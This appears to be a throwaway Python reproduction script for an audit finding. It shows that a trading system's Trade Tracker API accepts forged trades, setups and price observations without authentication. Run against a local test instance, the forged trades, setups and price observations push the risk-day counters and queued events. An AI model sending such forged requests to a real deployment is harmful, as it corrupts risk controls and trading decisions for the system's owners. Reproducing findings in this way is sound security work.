"""R-003 (Tracker part) THROWAWAY reproduction: unauthenticated forged trades/outcomes in the Trade Tracker.
In-process TestClient on a temp sqlite, lifespan NOT started (no network workers). Usage: python repro_tracker_forgery.py <extracted>/mia"""
import sys, os, tempfile
from datetime import datetime, timezone, timedelta
from pathlib import Path
ROOT = Path(sys.argv[1]).resolve(); sys.path.insert(0, str(ROOT)); os.chdir(ROOT)
from fastapi.testclient import TestClient
from trade_tracker.api import create_app
from trade_tracker.storage import TradeRepository
tmp = Path(tempfile.mkdtemp(prefix="R_trk_"))
repo = TradeRepository(tmp / "t.sqlite3"); repo.initialize()
c = TestClient(create_app(repo))
def show(l, r): print(f"{l:80s} -> HTTP {r.status_code} {r.text[:120]!r}")
day = "2026-10-06"
before = c.get(f"/api/tracker/risk-day?date={day}").json(); print("risk-day before:", before)
for i in range(3):   # three forged CLOSED losing paper trades, today (IST)
    show(f"forged losing trade {i+1} (no Origin, no credential)", c.post("/api/tracker/trades", json={
        "id": f"forged-{i}", "created_at": f"{day}T05:00:00+00:00", "instrument": "NIFTY", "direction": "CE", "state": "CLOSED",
        "entry_price": 100, "exit_price": 60, "lot_size": 65, "decision_id": f"d{i}"}))
print("risk-day after :", c.get(f"/api/tracker/risk-day?date={day}").json())
setup = {"trade_id": "forged-setup", "forecast_id": "f", "decision_id": "d", "underlying": "NIFTY", "strike": 25000, "provider_symbol": "NFO:NIFTY26OCT25000CE",
         "instrument_token": "1", "option_type": "CE", "expiry": (datetime.now(timezone.utc)+timedelta(days=7)).isoformat(), "triggered_at": (datetime.now(timezone.utc)-timedelta(minutes=30)).isoformat(),
         "entry": 100, "stop": 80, "target_1": 120, "target_2": 140, "underlying_invalidation": 24900, "lot_size": 65, "mode": "ALERT"}
show("forged ALERT-mode trade setup", c.post("/api/trades", json=setup))
obs = {"event_id": "forged-obs-1", "observed_at": datetime.now(timezone.utc).isoformat(), "instrument_token": "1", "provider_symbol": "NFO:NIFTY26OCT25000CE",
       "underlying": "NIFTY", "premium": 150.0, "spot": 25100.0, "quality": "VALID", "mode": "LIVE"}
show("forged LIVE price observation premium=150 (>= target_2)", c.post("/api/trades/forged-setup/observations", json=obs))
print("outbox (events queued toward Orchestrator inbox):", c.get("/api/tracker/outbox").json())

obs2 = {**obs, "event_id": "forged-obs-2", "observed_at": datetime.now(timezone.utc).isoformat(), "premium": 145.0}
show("forged LIVE observation #2 premium=145", c.post("/api/trades/forged-setup/observations", json=obs2))
print("active trades:", [(r["trade_id"], r["state"]) for r in c.get("/api/trades/active").json()["items"]])
print("outbox:", c.get("/api/tracker/outbox").json()["counts"])

# --- risk-day manipulation: forged STOP_HIT / TARGET_2_HIT lifecycles change what the Orchestrator risk engine reads
def lifecycle(tid, premium, mode="PAPER"):
    st = {**setup, "trade_id": tid, "decision_id": tid, "forecast_id": tid, "mode": mode, "provider_symbol": f"NFO:{tid}", "instrument_token": tid[-3:].encode().hex()}
    c.post("/api/trades", json=st)
    c.post(f"/api/trades/{tid}/observations", json={**obs, "event_id": f"{tid}-o", "provider_symbol": st["provider_symbol"], "instrument_token": st["instrument_token"],
           "observed_at": datetime.now(timezone.utc).isoformat(), "premium": premium})
today = datetime.now(timezone(timedelta(hours=5, minutes=30))).date().isoformat()
rd = lambda: {k: v for k, v in c.get(f"/api/tracker/risk-day?date={today}").json().items() if k in ("trades_taken","trades_closed","consecutive_losses","daily_loss_rupees","daily_loss_premium_points")}
print("risk-day today, empty            :", rd())
lifecycle("lossA", 70); lifecycle("lossB", 70)
print("after 2 forged STOP_HIT (PAPER)  :", rd())
lifecycle("winC", 150)
print("after 1 forged TARGET_2_HIT      :", rd())
